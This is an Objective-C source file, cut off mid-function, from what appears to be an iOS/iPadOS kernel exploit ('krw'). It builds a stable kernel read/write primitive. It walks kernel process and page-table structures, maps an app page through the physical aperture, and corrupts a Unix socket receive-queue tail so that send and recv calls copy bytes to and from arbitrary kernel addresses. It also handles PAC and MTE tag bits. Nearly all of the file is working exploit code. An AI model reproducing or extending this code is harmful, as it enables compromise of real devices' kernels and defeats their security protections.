#import "krw_internal.h"

#import <errno.h>
#import <limits.h>
#import <string.h>
#import <sys/mman.h>
#import <sys/socket.h>
#import <unistd.h>

static NSString *const KRWSocketErrorDomain = @"com.0xjohnny.krw";
static const uint64_t kSocketPageSize = 0x4000ULL;
static const uint64_t kSocketScratchSpan = 0x40ULL;
static const size_t kSocketWriteBufferLimit = 1U << 20;

// A live heap pointer can contain PAC bits above its virtual-address bits. On
// 42-bit iPhone kernels, bits 59:56 instead carry the MTE allocation tag that
// the CPU checks on dereference. Strip PAC by rebuilding the canonical address,
// but preserve that four-bit tag for every later kernel access.
static uint64_t SocketCanonicalPointer(uint64_t raw, uint32_t bits) {
    if (bits != 39 && bits != 42) return 0;
    const uint64_t mask = (UINT64_C(1) << bits) - 1;
    uint64_t value = raw & mask;
    return (value & (UINT64_C(1) << (bits - 1))) ? value | ~mask : value;
}

static uint64_t SocketPreflightPointer(uint64_t raw, uint32_t bits) {
    const uint64_t canonical = SocketCanonicalPointer(raw, bits);
    const uint64_t tagMask = UINT64_C(0x0f00000000000000);
    return bits == 42 ?
        (canonical & ~tagMask) | (raw & tagMask) : canonical;
}

static BOOL IsSocketPreflightPointer(uint64_t value, uint32_t bits) {
    const uint64_t canonical = SocketCanonicalPointer(value, bits);
    if (!canonical || canonical == UINT64_MAX) return NO;
    const uint64_t tagMask = UINT64_C(0x0f00000000000000);
    const uint64_t access = bits == 42 ?
        (canonical & ~tagMask) | (value & tagMask) : canonical;
    if (value != access) return NO;
    uint64_t top = canonical >> 32;
    return bits == 39 ?
        top >= UINT64_C(0xffffff80) && top <= UINT64_C(0xfffffffe) :
        top >= UINT64_C(0xfffffc00) && top <= UINT64_C(0xfffffffe);
}

// A 42-bit pmap can expose page-table pages through a separate physical
// aperture whose addresses begin with 0xfffffd. These are kernel mappings,
// but they are not 42-bit logical pointers and do not carry an MTE allocation
// tag. Keep the complete address. The page-table walk and marker readback
// below prove the mapping before the socket uses it.
static BOOL IsSocketAperturePointer(uint64_t value, uint32_t bits) {
    return bits == 42 && value != 0 && value != UINT64_MAX &&
        (value >> 40) == UINT64_C(0xfffffd);
}

static uint64_t SocketMappingPointer(uint64_t raw, uint32_t bits) {
    return IsSocketAperturePointer(raw, bits) ? raw :
        SocketPreflightPointer(raw, bits);
}

static BOOL IsSocketMappingPointer(uint64_t value, uint32_t bits) {
    return IsSocketAperturePointer(value, bits) ||
        IsSocketPreflightPointer(value, bits);
}

// The exact kernel's process table hashes the app-controlled 32-bit PID.
// A bucket link points 0xa0 bytes into its process object. Checking the PID
// at link-0x40 prevents a hash collision from selecting another process.
static uint32_t SocketPIDHash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

// This app-owned page is visible at a verified kernel physical-aperture
// address for one locked-page lifetime. A Unix receive queue normally owns
// its message header. The one-time tail change makes it use this app-owned
// header, so the app can choose the data address before each socket call.
// The kernel copies only the bytes in [data, data + length) for a peek, or
// [data + length, data + extentSize) while it appends a short message.
// The kernelcache resolver admits this carrier only when the complete socket
// append and physical-aperture instruction flows match. The structure below
// is the common byte layout proved by those flows on the supported kernels.
typedef struct {
    uint64_t next;
    uint64_t nextPacket;
    uint64_t data;
    int32_t length;
    uint16_t type;
    uint16_t flags;
    uint64_t extentData;
    uint64_t extentFree;
    uint32_t extentSize;
    uint32_t extentPadding;
    uint64_t extentArgument;
    uint64_t extentReference;
} KRWSocketMessageHeader;
_Static_assert(sizeof(KRWSocketMessageHeader) == 0x48,
               "socket message header size");
_Static_assert(offsetof(KRWSocketMessageHeader, data) == 0x10,
               "socket message data offset");
_Static_assert(offsetof(KRWSocketMessageHeader, extentReference) == 0x40,
               "socket message reference offset");

// One physical-aperture entry maps pageCount consecutive 16 KiB physical
// pages from physicalStart to kernel addresses from virtualStart. XNU owns
// this table for the current boot. A different entry can map each page-table
// level, so a root-table address offset cannot translate its children.
typedef struct {
    uint64_t physicalStart;
    uint64_t virtualStart;
    uint64_t pageCount;
    BOOL boundsLoaded;
    BOOL virtualLoaded;
} KRWPAPTRange;

@interface KRWContext (SocketCarrierPrivate)
- (BOOL)installStableSocketCarrierWithError:(NSError **)error;
@end

@implementation KRWContext (SocketCarrier)

#pragma mark - Socket carrier

- (void)resetSocketCarrierState {
    memset(&_socket, 0, sizeof(_socket));
    _socket.fds[0] = -1;
    _socket.fds[1] = -1;
}

- (BOOL)supportsStableSocketCarrier {
    return _target.hwxCPUSubtype != 0 &&
        _target.socketCompatible &&
        _target.socketPIDHashDescriptor != 0 &&
        _target.socketApertureCountPointer != 0 &&
        _target.socketApertureTablePointer != 0 &&
        _target.socketDebug != 0;
}

- (BOOL)isStableSocketCarrierActive {
    return _socket.active && _socket.aneStopped &&
        !_socket.faulted && !_socket.queueRestored;
}

- (BOOL)openStableSocketCarrierWithError:(NSError **)error {
    if (_socket.active) {
        if (_socket.queueRestored) {
            return [self fail:@"socket carrier cleanup is incomplete"
                             code:89 error:error];
        }
        return YES;
    }
    return [self installStableSocketCarrierWithError:error];
}

- (void)markStableSocketCarrierANEStopped {
    _socket.aneStopped = _socket.active;
}

- (BOOL)installStableSocketCarrierWithError:(NSError **)error {
    if (!self.ready || ![self supportsStableSocketCarrier]) {
        return [self fail:@"socket carrier requires a verified derived layout"
                         code:89 error:error];
    }

    // Socket setup uses many model loads per eight-byte kernel read. Stop a
    // read retry after its mapped store is visible to bound that setup work.
    [_transport setStopReadRetriesAfterObservedStore:YES];

    const uint64_t pageMask = kSocketPageSize - 1;
    const uint32_t vaBits = (_target.staticKernelBase >> 40) ==
        UINT64_C(0xffffff) ? 39 : 42;
    const uint64_t tableMask = UINT64_C(0x0000ffffffffc000);
    const unsigned shifts[3] = {36, 25, 14};
    const uint64_t indexMasks[3] = {
        vaBits == 42 ? UINT64_C(0x3f) : UINT64_C(0x7),
        UINT64_C(0x7ff), UINT64_C(0x7ff),
    };
    const uint64_t originalMarker = UINT64_C(0x4d4255464f524947);
    const uint64_t changedMarker = UINT64_C(0x4d4255464348414e);
    void *page = MAP_FAILED;
    BOOL locked = NO, passed = NO, queueRestored = NO;
    BOOL scratchSaved = NO, scratchNeedsRestore = NO;
    BOOL scratchRestored = NO;
    BOOL setupReadSessionOpen = NO;
    int fds[2] = {-1, -1};
    uint64_t pageAlias = 0, pagePhysical = 0, selfProc = 0;
    uint64_t socketAddress = 0, savedQueue[6] = {0};
    uint64_t scratchAddress = 0, scratchBaseline = 0;
    unsigned setupWrites = 0;
    __block NSString *failure = nil;
    __block NSError *operationError = nil;
    __block NSUInteger reads = 0;
    BOOL (^readWord)(uint64_t, uint64_t *, NSString *) =
        ^BOOL(uint64_t address, uint64_t *value, NSString *label) {
            if (reads >= 256) {
                failure = @"socket carrier setup reached its 256-read limit";
                return NO;
            }
            if (![self readAtAddress:address output:value
                                size:sizeof(*value)
                               error:&operationError]) {
                failure = [NSString stringWithFormat:@"%@ read failed: %@",
                    label, operationError.localizedDescription ?: @"unknown"];
                return NO;
            }
            ++reads;
            return YES;
        };
    BOOL (^readPointer)(uint64_t, uint64_t *, NSString *) =
        ^BOOL(uint64_t address, uint64_t *value, NSString *label) {
            uint64_t raw = 0;
            if (!readWord(address, &raw, label)) return NO;
            *value = SocketPreflightPointer(raw, vaBits);
            if (!IsSocketPreflightPointer(*value, vaBits)) {
                failure = [NSString stringWithFormat:
                    @"%@ is not a kernel pointer: %@", label, KRWHex64(raw)];
                return NO;
            }
            return YES;
        };

    @try {
        do {
            NSError *sessionError = nil;
            BOOL sessionStarted =
                [self beginBulkReadSessionWithError:&sessionError];
            setupReadSessionOpen = [self isBulkReadSessionActive];
            if (!sessionStarted) {
                failure = [NSString stringWithFormat:
                    @"socket setup read session failed: %@",
                    sessionError.localizedDescription ?: @"unknown"];
                break;
            }
            [self emit:@"KRW inspecting socket carrier state"];

            if (socketpair(AF_UNIX, SOCK_STREAM, 0, fds) != 0) {
                failure = [NSString stringWithFormat:
                    @"Unix socket pair failed: %s", strerror(errno)];
                break;
            }
            uint8_t emptyByte = 0;
            if (recv(fds[1], &emptyByte, 1, MSG_DONTWAIT) != -1 ||
                (errno != EAGAIN && errno != EWOULDBLOCK)) {
                failure = @"new Unix receive queue is not empty";
                break;
            }
            int lowWater = 0, highWater = 0;
            // XNU initializes the receive memory limit to eight times the
            // byte limit on this build. The read-only target preflight saw
            // 65,536 and 8,192 bytes, respectively. iPadOS denies the
            // matching sysctl read to this app.
            const int wasteFactor = 8;
            socklen_t lowWaterSize = sizeof(lowWater);
            socklen_t highWaterSize = sizeof(highWater);
            int lowStatus = getsockopt(fds[1], SOL_SOCKET, SO_RCVLOWAT,
                                       &lowWater, &lowWaterSize);
            int lowErrno = errno;
            int highStatus = getsockopt(fds[1], SOL_SOCKET, SO_RCVBUF,
                                        &highWater, &highWaterSize);
            int highErrno = errno;
            if (lowStatus || highStatus ||
                lowWaterSize != sizeof(lowWater) ||
                highWaterSize != sizeof(highWater) ||
                lowWater != 1 || highWater < 64 ||
                highWater > 0x100000 ||
                highWater > INT32_MAX / wasteFactor) {
                failure = [NSString stringWithFormat:
                    @"receive limits low=%d/%d errno=%d size=%u high=%d/%d errno=%d size=%u",
                    lowStatus, lowWater, lowErrno, lowWaterSize,
                    highStatus, highWater, highErrno, highWaterSize];
                break;
            }
            savedQueue[0] = (uint64_t)(uint32_t)highWater << 32;
            savedQueue[1] =
                (uint64_t)(uint32_t)(highWater * wasteFactor) << 32;
            savedQueue[2] = (uint64_t)(uint32_t)lowWater << 32;

            page = mmap(NULL, kSocketPageSize, PROT_READ | PROT_WRITE,
                        MAP_ANON | MAP_PRIVATE, -1, 0);
            if (page == MAP_FAILED || ((uintptr_t)page & pageMask)) {
                failure = @"socket carrier could not allocate an aligned page";
                break;
            }
            if (mlock(page, kSocketPageSize) != 0) {
                failure = [NSString stringWithFormat:
                    @"socket carrier could not lock its page: %s",
                    strerror(errno)];
                break;
            }
            locked = YES;
            memset(page, 0, kSocketPageSize);
            uint64_t *marker = (uint64_t *)((uint8_t *)page + 0x300);
            *marker = originalMarker;

            // The app chooses one locked 16 KiB page. The kernel owns its
            // page table. Walk three entries and accept a physical-aperture
            // alias only if the app's marker reads back from that address.
            uint64_t descriptor = 0;
            if (!readWord(_target.socketPIDHashDescriptor + self.slide,
                          &descriptor, @"process hash descriptor")) break;
            unsigned shift = (unsigned)((descriptor >> 48) & 0xff);
            if (shift < 32 || shift > 63) {
                failure = @"process hash descriptor has an invalid shift";
                break;
            }
            uint64_t mask = UINT64_MAX >> shift;
            // The kernel packs the bucket-mask shift into bits 55:48 of this
            // descriptor. The low virtual-address bits identify the bucket
            // table. On a 42-bit kernel, bits 59:56 still hold the table's
            // four-bit MTE allocation tag. Keep that tag for every table
            // access. Rebuilding an untagged address reaches the same byte
            // but makes the CPU reject the dereference.
            uint64_t hashTable =
                SocketPreflightPointer(descriptor, vaBits);
            uint64_t index = SocketPIDHash((uint32_t)getpid()) & mask;
            if (mask < 7 || mask > UINT32_MAX ||
                (mask & (mask + 1)) != 0 ||
                !IsSocketPreflightPointer(hashTable, vaBits) ||
                (hashTable & 7) != 0 || index > mask) {
                failure = @"process hash bucket is outside its guarded table";
                break;
            }
            uint64_t rawLink = 0;
            if (!readWord(hashTable + index * 8, &rawLink,
                          @"process hash bucket")) break;
            for (unsigned depth = 0; depth < 16 && rawLink; ++depth) {
                uint64_t link = SocketPreflightPointer(rawLink, vaBits);
                uint64_t pidWord = 0;
                if (!IsSocketPreflightPointer(link, vaBits) ||
                    (link & 7) != 0 || link < 0xa0 ||
                    !readWord(link - 0x40, &pidWord,
                              @"process hash PID")) break;
                if ((uint32_t)pidWord == (uint32_t)getpid()) {
                    selfProc = link - 0xa0;
                    break;
                }
                if (!readWord(link, &rawLink,
                              @"process hash collision link")) break;
            }
            if (!selfProc) {
                failure = failure ?: @"app PID is absent from its process hash bucket";
                break;
            }
            uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
            uint64_t rootVA = 0, rootPA = 0;
            if (!readPointer(selfProc + 0x18, &procRO,
                             @"process read-only data") ||
                !readPointer(procRO + 0x8, &task, @"app task") ||
                !readPointer(task + 0x28, &map, @"app map") ||
                !readPointer(map + 0x58, &pmap, @"app pmap") ||
                !readWord(pmap, &rootVA, @"app page-table root") ||
                !readWord(pmap + 8, &rootPA,
                          @"app physical page-table root")) break;
            uint64_t rawRootVA = rootVA;
            rootVA = SocketMappingPointer(rawRootVA, vaBits);
            if (!IsSocketMappingPointer(rootVA, vaBits) || !rootPA ||
                (rootVA & pageMask) != (rootPA & pageMask)) {
                failure = [NSString stringWithFormat:
                    @"app page-table root is invalid raw=%@ access=%@ physical=%@ offsets=%#llx/%#llx va_bits=%u",
                    KRWHex64(rawRootVA), KRWHex64(rootVA), KRWHex64(rootPA),
                    rootVA & pageMask, rootPA & pageMask, vaBits];
                break;
            }
            uint64_t paptTable = 0;
            if (!readPointer(_target.socketApertureTablePointer + self.slide,
                             &paptTable, @"physical-aperture table")) break;
            KRWPAPTRange rangeStorage[64] = {0};
            KRWPAPTRange *rangeCache = rangeStorage;
            __block BOOL rangeCountKnown = NO;
            __block unsigned rangeCount = 0;

            // The app supplies its page address. Each page-table entry
            // supplies a 16 KiB physical page base. Each live range gives
            // a physical start, a virtual start, and a count of 16 KiB
            // pages. Use a range only when start <= page < start + count
            // * 16 KiB, the arithmetic fits, and the mapped kernel span is
            // valid. Scan at most 64 ranges, starting with the first range.
            // Never read a candidate alias before these checks.
            NSInteger (^tryRange)(unsigned, uint64_t, uint64_t *) =
                ^NSInteger(unsigned rangeIndex, uint64_t physical,
                           uint64_t *alias) {
                KRWPAPTRange *range = &rangeCache[rangeIndex];
                uint64_t entry = 0, lastField = 0;
                if (__builtin_add_overflow(paptTable,
                        (uint64_t)rangeIndex * 24, &entry) ||
                    __builtin_add_overflow(entry, 16, &lastField) ||
                    !IsSocketPreflightPointer(entry, vaBits) ||
                    !IsSocketPreflightPointer(lastField, vaBits)) {
                    failure = @"physical-aperture table entry is invalid";
                    return -1;
                }
                if (!range->boundsLoaded) {
                    uint64_t countWord = 0;
                    if (!readWord(entry, &range->physicalStart,
                                  @"physical-aperture range start") ||
                        !readWord(lastField, &countWord,
                                  @"physical-aperture page count")) return -1;
                    if (countWord > UINT32_MAX) {
                        failure = @"physical-aperture page count does not fit";
                        return -1;
                    }
                    range->pageCount = (uint32_t)countWord;
                    range->boundsLoaded = YES;
                }
                uint64_t span = 0, physicalEnd = 0;
                if (!range->physicalStart ||
                    (range->physicalStart & pageMask) != 0 ||
                    range->pageCount == 0 ||
                    range->pageCount > 0x100000 ||
                    __builtin_mul_overflow(range->pageCount,
                                           kSocketPageSize, &span) ||
                    __builtin_add_overflow(range->physicalStart, span,
                                           &physicalEnd)) {
                    failure = @"physical-aperture range bounds are invalid";
                    return -1;
                }
                if (physical < range->physicalStart ||
                    physical >= physicalEnd) return 0;
                if (!range->virtualLoaded) {
                    uint64_t rawVirtualStart = 0;
                    if (!readWord(entry + 8, &rawVirtualStart,
                                  @"physical-aperture mapped start"))
                        return -1;
                    range->virtualStart =
                        SocketMappingPointer(rawVirtualStart, vaBits);
                    if (!IsSocketMappingPointer(range->virtualStart,
                                                vaBits)) {
                        failure = @"physical-aperture mapped start is invalid";
                        return -1;
                    }
                    range->virtualLoaded = YES;
                }
                uint64_t mapped = 0, virtualEnd = 0;
                if ((range->virtualStart & pageMask) != 0 ||
                    __builtin_add_overflow(range->virtualStart, span,
                                           &virtualEnd) ||
                    __builtin_add_overflow(range->virtualStart,
                            physical - range->physicalStart, &mapped) ||
                    !IsSocketMappingPointer(mapped, vaBits) ||
                    !IsSocketMappingPointer(virtualEnd - 1, vaBits)) {
                    failure = @"physical-aperture mapped range is invalid";
                    return -1;
                }
                *alias = mapped;
                return 1;
            };
            BOOL (^mapPhysical)(uint64_t, uint64_t *) =
                ^BOOL(uint64_t physical, uint64_t *alias) {
                if (!physical || (physical & pageMask) != 0) {
                    failure = @"physical-aperture target is not a 16 KiB page";
                    return NO;
                }
                NSInteger found = tryRange(0, physical, alias);
                if (found != 0) return found > 0;
                if (!rangeCountKnown) {
                    uint64_t countPointer = 0, countWord = 0;
                    if (!readPointer(
                            _target.socketApertureCountPointer + self.slide,
                            &countPointer, @"physical-aperture range count") ||
                        !readWord(countPointer, &countWord,
                                  @"physical-aperture live range count"))
                        return NO;
                    if (countWord == 0 || countWord > 64) {
                        failure = @"physical-aperture range count is invalid";
                        return NO;
                    }
                    rangeCount = (unsigned)countWord;
                    rangeCountKnown = YES;
                }
                for (unsigned rangeIndex = 1;
                     rangeIndex < rangeCount; ++rangeIndex) {
                    found = tryRange(rangeIndex, physical, alias);
                    if (found != 0) return found > 0;
                }
                failure = @"physical page is absent from aperture ranges";
                return NO;
            };

            uint64_t table = rootVA, tablePhysical[3] = {rootPA, 0, 0};
            uint64_t leaf = 0;
            for (unsigned level = 0; level < 3; ++level) {
                uint64_t tableIndex =
                    ((uintptr_t)page >> shifts[level]) & indexMasks[level];
                if (!readWord(table + tableIndex * 8, &leaf,
                              @"app page-table entry")) break;
                if ((leaf & 3) != 3) {
                    failure = @"app page-table entry is invalid";
                    break;
                }
                if (level < 2) {
                    tablePhysical[level + 1] = leaf & tableMask;
                    if (!mapPhysical(tablePhysical[level + 1], &table)) {
                        failure = failure ?:
                            @"app child page table is not mapped";
                        break;
                    }
                }
            }
            if (failure) break;
            pagePhysical = leaf & tableMask;
            if (!mapPhysical(pagePhysical, &pageAlias)) break;
            uint64_t observed = 0;
            if (!readWord(pageAlias + 0x300, &observed,
                          @"shared-page marker") ||
                observed != originalMarker) {
                failure = failure ?: @"shared-page alias marker did not match";
                break;
            }

            uint64_t fileTable = 0, fileproc = 0, fileglob = 0;
            uint64_t slot = 0;
            if (!readPointer(selfProc + 0xf8, &fileTable,
                             @"process file table") ||
                __builtin_mul_overflow((uint64_t)fds[1], 8ULL, &slot) ||
                __builtin_add_overflow(fileTable, slot, &slot) ||
                !readPointer(slot, &fileproc, @"receive fileproc") ||
                !readPointer(fileproc + 0x10, &fileglob,
                             @"receive fileglob") ||
                !readPointer(fileglob + 0x38, &socketAddress,
                             @"receive socket")) {
                failure = failure ?: @"receive descriptor chain is invalid";
                break;
            }

            // The new socket has zero queued bytes, control bytes, and
            // buffer links. Its limits were read before the ANE setup.
            uint64_t flagsAndIdeal = 0, socketDebug = 0;
            if (!readWord(socketAddress + 0xf0, &flagsAndIdeal,
                          @"receive buffer flags") ||
                !readWord(_target.socketDebug + self.slide,
                          &socketDebug, @"socket debug setting")) break;
            if ((uint32_t)socketDebug != 0 ||
                ((uint32_t)flagsAndIdeal & 0x104) != 0x104 ||
                ((uint32_t)flagsAndIdeal & 0x1000) != 0) {
                failure = @"receive queue cannot use message compression";
                break;
            }

            NSError *sessionEndError = nil;
            if (![self endBulkReadSessionWithError:&sessionEndError]) {
                failure = [NSString stringWithFormat:
                    @"socket setup read cleanup failed: %@",
                    sessionEndError.localizedDescription ?: @"unknown"];
                break;
            }
            setupReadSessionOpen = NO;

            KRWSocketMessageHeader *message =
                (KRWSocketMessageHeader *)((uint8_t *)page + 0x100);
            message->data = socketAddress + 0x70;
            message->length = 0;
            message->type = 1;       // MT_DATA: ordinary socket payload.
            message->flags = 1;      // M_EXT: data has a separate extent.
            message->extentData = socketAddress + 0x70;
            message->extentSize = sizeof(savedQueue);
            message->extentReference = pageAlias + 0x200;
            __sync_synchronize();

            // ANE changes only the tail pointer. The kernel's next socket
            // send copies 48 app-supplied bytes through that tail. The copy
            // sets the count, first buffer, tail, and last-record link in
            // one operation before this thread calls receive.
            setupWrites |= 1U << 4;
            if (![self write64MaxAtAddress:socketAddress + 0x90
                                   value:pageAlias + 0x100
                                   error:&operationError]) {
                failure = [NSString stringWithFormat:
                    @"receive tail install failed: %@",
                    operationError.localizedDescription ?: @"unknown"];
                break;
            }
            uint64_t installQueue[6];
            memcpy(installQueue, savedQueue, sizeof(installQueue));
            for (unsigned link = 3; link < 6; ++link)
                installQueue[link] = pageAlias + 0x100;
            setupWrites = 0x3f;
            if (send(fds[0], installQueue, sizeof(installQueue),
                     MSG_DONTWAIT) != sizeof(installQueue)) {
                failure = @"socket did not install the complete receive queue";
                break;
            }
            // The first send leaves 48 queued bytes and a 48-byte message.
            // A second send uses the carrier to set the byte count to eight.
            // The kernel adds eight after it copies this count word.
            message->length = 0;
            message->extentSize = 8;
            __sync_synchronize();
            if (send(fds[0], &savedQueue[0], 8, MSG_DONTWAIT) != 8) {
                failure = @"socket did not set its eight-byte receive count";
                break;
            }
            message->data = pageAlias + 0x300;
            message->extentData = pageAlias + 0x300;
            message->length = 8;
            __sync_synchronize();

            uint64_t value = 0;
            if (recv(fds[1], &value, sizeof(value),
                     MSG_PEEK | MSG_DONTWAIT) != sizeof(value) ||
                value != originalMarker) {
                failure = [NSString stringWithFormat:
                    @"socket carrier read failed errno=%d value=%@",
                    errno, KRWHex64(value)];
                break;
            }
            message->length = 0;
            __sync_synchronize();
            if (send(fds[0], &changedMarker, sizeof(changedMarker), 0) !=
                    sizeof(changedMarker) || *marker != changedMarker) {
                failure = @"socket carrier did not write the app page";
                break;
            }
            message->length = 0;
            __sync_synchronize();
            if (send(fds[0], &originalMarker, sizeof(originalMarker), 0) !=
                    sizeof(originalMarker) || *marker != originalMarker) {
                failure = @"socket carrier did not restore the app page";
                break;
            }
            message->length = 8;
            __sync_synchronize();

            // The app cannot address this kernel scratch cell directly.
            // Its 64-byte reserved span is inside the derived writable
            // scratch window. The socket reads and later restores exactly
            // the first eight bytes without another ANE call.
            scratchAddress = self.reversibleScratchBase;
            if (!scratchAddress ||
                !KRWIsCanonicalKernelAddress(scratchAddress) ||
                (scratchAddress & 7) != 0) {
                failure = @"reversible kernel scratch cell is unavailable";
                break;
            }
            message->data = scratchAddress;
            message->extentData = scratchAddress;
            message->extentSize = 8;
            message->length = 8;
            __sync_synchronize();
            if (recv(fds[1], &scratchBaseline, sizeof(scratchBaseline),
                     MSG_PEEK | MSG_DONTWAIT) != sizeof(scratchBaseline)) {
                failure = @"socket carrier did not read kernel scratch";
                break;
            }
            scratchSaved = YES;
            uint64_t scratchChanged =
                scratchBaseline ^ UINT64_C(0x0101010101010101);
            scratchNeedsRestore = YES;
            message->length = 0;
            __sync_synchronize();
            if (send(fds[0], &scratchChanged, sizeof(scratchChanged),
                     MSG_DONTWAIT) != sizeof(scratchChanged)) {
                failure = @"socket carrier did not write kernel scratch";
                break;
            }
            message->length = 8;
            __sync_synchronize();
            value = 0;
            if (recv(fds[1], &value, sizeof(value),
                     MSG_PEEK | MSG_DONTWAIT) != sizeof(value) ||
                value != scratchChanged) {
                failure = @"socket carrier kernel write did not read back";
                break;
            }
            message->length = 0;
            __sync_synchronize();
            if (send(fds[0], &scratchBaseline, sizeof(scratchBaseline),
                     MSG_DONTWAIT) != sizeof(scratchBaseline)) {
                failure = @"socket carrier did not restore kernel scratch";
                break;
            }
            message->length = 8;
            __sync_synchronize();
            value = 0;
            if (recv(fds[1], &value, sizeof(value),
                     MSG_PEEK | MSG_DONTWAIT) != sizeof(value) ||
                value != scratchBaseline) {
                failure = @"socket carrier kernel restore did not read back";
                break;
            }
            scratchNeedsRestore = NO;
            scratchRestored = YES;
            // Socket writes raise the receive byte count. Before the public
            // API starts, return it to eight bytes so the paired sender keeps
            // its original capacity.
            message->data = socketAddress + 0x70;
            message->extentData = socketAddress + 0x70;
            message->extentSize = 8;
            message->length = 0;
            __sync_synchronize();
            if (send(fds[0], &savedQueue[0], 8, MSG_DONTWAIT) != 8) {
                failure = @"socket carrier count normalization failed";
                break;
            }
            message->data = pageAlias + 0x300;
            message->extentData = pageAlias + 0x300;
            message->length = 8;
            __sync_synchronize();
            value = 0;
            if (recv(fds[1], &value, 8, MSG_PEEK | MSG_DONTWAIT) != 8 ||
                value != originalMarker) {
                failure = @"socket carrier normalization read failed";
                break;
            }
            passed = YES;
        } while (0);
    } @finally {
        if (setupReadSessionOpen) {
            NSError *sessionEndError = nil;
            if (![self endBulkReadSessionWithError:&sessionEndError]) {
                failure = [NSString stringWithFormat:
                    @"%@; setup read cleanup failed: %@",
                    failure ?: @"socket setup failed",
                    sessionEndError.localizedDescription ?: @"unknown"];
            }
            setupReadSessionOpen = NO;
        }
        if (scratchNeedsRestore && scratchSaved &&
            setupWrites == 0x3f && page != MAP_FAILED &&
            fds[0] >= 0 && fds[1] >= 0) {
            KRWSocketMessageHeader *message =
                (KRWSocketMessageHeader *)((uint8_t *)page + 0x100);
            message->data = scratchAddress;
            message->extentData = scratchAddress;
            message->extentSize = 8;
            message->length = 0;
            __sync_synchronize();
            if (send(fds[0], &scratchBaseline, 8, MSG_DONTWAIT) == 8) {
                message->length = 8;
                __sync_synchronize();
                uint64_t observedScratch = 0;
                scratchRestored = recv(fds[1], &observedScratch, 8,
                    MSG_PEEK | MSG_DONTWAIT) == 8 &&
                    observedScratch == scratchBaseline;
                scratchNeedsRestore = !scratchRestored;
            }
        }
        if (scratchNeedsRestore) {
            failure = failure ?: @"socket carrier scratch restore failed";
        }
        if (passed && scratchRestored && !scratchNeedsRestore) {
            _socket.page = page;
            _socket.fds[0] = fds[0];
            _socket.fds[1] = fds[1];
            _socket.kernelSocket = socketAddress;
            memcpy(_socket.savedQueue, savedQueue, sizeof(savedQueue));
            _socket.active = YES;
        } else {
            // This final short send is the ANE-free teardown. Its
            // destination spans the queue byte count, limits, and three links.
            // Writing -48 as the byte count makes sbcompress's later +48 update
            // return the count to zero. No fake message may remain at close.
            if (setupWrites == 0x3f &&
                page != MAP_FAILED && fds[0] >= 0 && fds[1] >= 0) {
                KRWSocketMessageHeader *message =
                    (KRWSocketMessageHeader *)((uint8_t *)page + 0x100);
                uint64_t finalQueue[6];
                memcpy(finalQueue, savedQueue, sizeof(finalQueue));
                finalQueue[0] = (savedQueue[0] & UINT64_C(0xffffffff00000000)) |
                    (uint32_t)(0U - (uint32_t)sizeof(finalQueue));
                message->data = socketAddress + 0x70;
                message->extentData = socketAddress + 0x70;
                message->extentSize = sizeof(finalQueue);
                message->length = 0;
                __sync_synchronize();
                if (send(fds[0], finalQueue, sizeof(finalQueue), 0) ==
                        sizeof(finalQueue)) {
                    uint8_t unused = 0;
                    ssize_t drained = recv(fds[1], &unused, 1, MSG_DONTWAIT);
                    queueRestored = drained == -1 &&
                        (errno == EAGAIN || errno == EWOULDBLOCK);
                }
            }
            if (!queueRestored && setupWrites) {
                // ANE remains active until activation succeeds. On setup failure,
                // restore every installed field before either file descriptor
                // closes or the app releases its shared page.
                BOOL repaired = YES;
                for (unsigned index = 0; index < 6; ++index) {
                    if (!(setupWrites & (1U << index))) continue;
                    NSError *repairError = nil;
                    BOOL wrote = index >= 3 && savedQueue[index] == 0 ?
                        [self zero64AtAddress:socketAddress + 0x70 + index * 8
                                       error:&repairError] :
                        [self write64ExactAtAddress:
                                socketAddress + 0x70 + index * 8
                                              value:savedQueue[index]
                                              error:&repairError];
                    if (!wrote) {
                        repaired = NO;
                        failure = [NSString stringWithFormat:
                            @"socket carrier cleanup failed at field %u: %@",
                            index, repairError.localizedDescription ?: @"unknown"];
                    }
                }
                queueRestored = repaired;
            }
            if (setupWrites == 0 || queueRestored) {
                if (fds[0] >= 0) close(fds[0]);
                if (fds[1] >= 0) close(fds[1]);
                if (page != MAP_FAILED) {
                    if (locked) munlock(page, kSocketPageSize);
                    munmap(page, kSocketPageSize);
                }
            } else {
                failure = failure ?: @"socket carrier cleanup retained resources";
            }
        }
        [_transport setStopReadRetriesAfterObservedStore:NO];
    }
    if (!passed || !_socket.active || !scratchRestored) {
        return [self fail:failure ?: @"stable socket carrier setup failed"
                         code:89 error:error];
    }
    return YES;
}

- (BOOL)socketCarrierReadAtAddress:(uint64_t)address
                           output:(void *)output
                             size:(size_t)size
                            error:(NSError **)error {
    if (!_socket.active || !_socket.aneStopped ||
        _socket.faulted || _socket.queueRestored ||
        !output || size == 0) {
        return [self fail:@"stable socket read has no ready carrier"
                         code:90 error:error];
    }
    uint64_t end = 0;
    if (!KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &end) ||
        !KRWIsCanonicalKernelAddress(end)) {
        return [self fail:@"stable socket read range is invalid"
                         code:90 error:error];
    }
    KRWSocketMessageHeader *message =
        (KRWSocketMessageHeader *)((uint8_t *)_socket.page + 0x100);
    uint8_t *destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    while (remaining) {
        // The caller supplies a mapped kernel range. One receive copies at
        // most eight bytes and never crosses its 16 KiB page boundary.
        size_t pageLeft = kSocketPageSize - (cursor & (kSocketPageSize - 1));
        size_t amount = MIN(remaining, MIN((size_t)8, pageLeft));
        message->data = cursor;
        message->extentData = cursor;
        message->extentSize = (uint32_t)amount;
        message->length = (int32_t)amount;
        __sync_synchronize();
        ssize_t copied = recv(_socket.fds[1], destination, amount,
                              MSG_PEEK | MSG_DONTWAIT);
        if (copied != (ssize_t)amount) {
            return [self fail:[NSString stringWithFormat:
                @"stable socket read copied %zd of %zu bytes at %@ errno=%d",
                copied, amount, KRWHex64(cursor), errno] code:90 error:error];
        }
        cursor += amount;
        destination += amount;
        remaining -= amount;
    }
    return YES;
}

- (BOOL)socketCarrierStoreChunkAtAddress:(uint64_t)address
                                   input:(const void *)input
                                    size:(size_t)size
                                   error:(NSError **)error {
    if (!_socket.active || !input || size == 0 || size > 8) {
        return [self fail:@"stable socket store has an invalid chunk"
                         code:91 error:error];
    }
    KRWSocketMessageHeader *message =
        (KRWSocketMessageHeader *)((uint8_t *)_socket.page + 0x100);
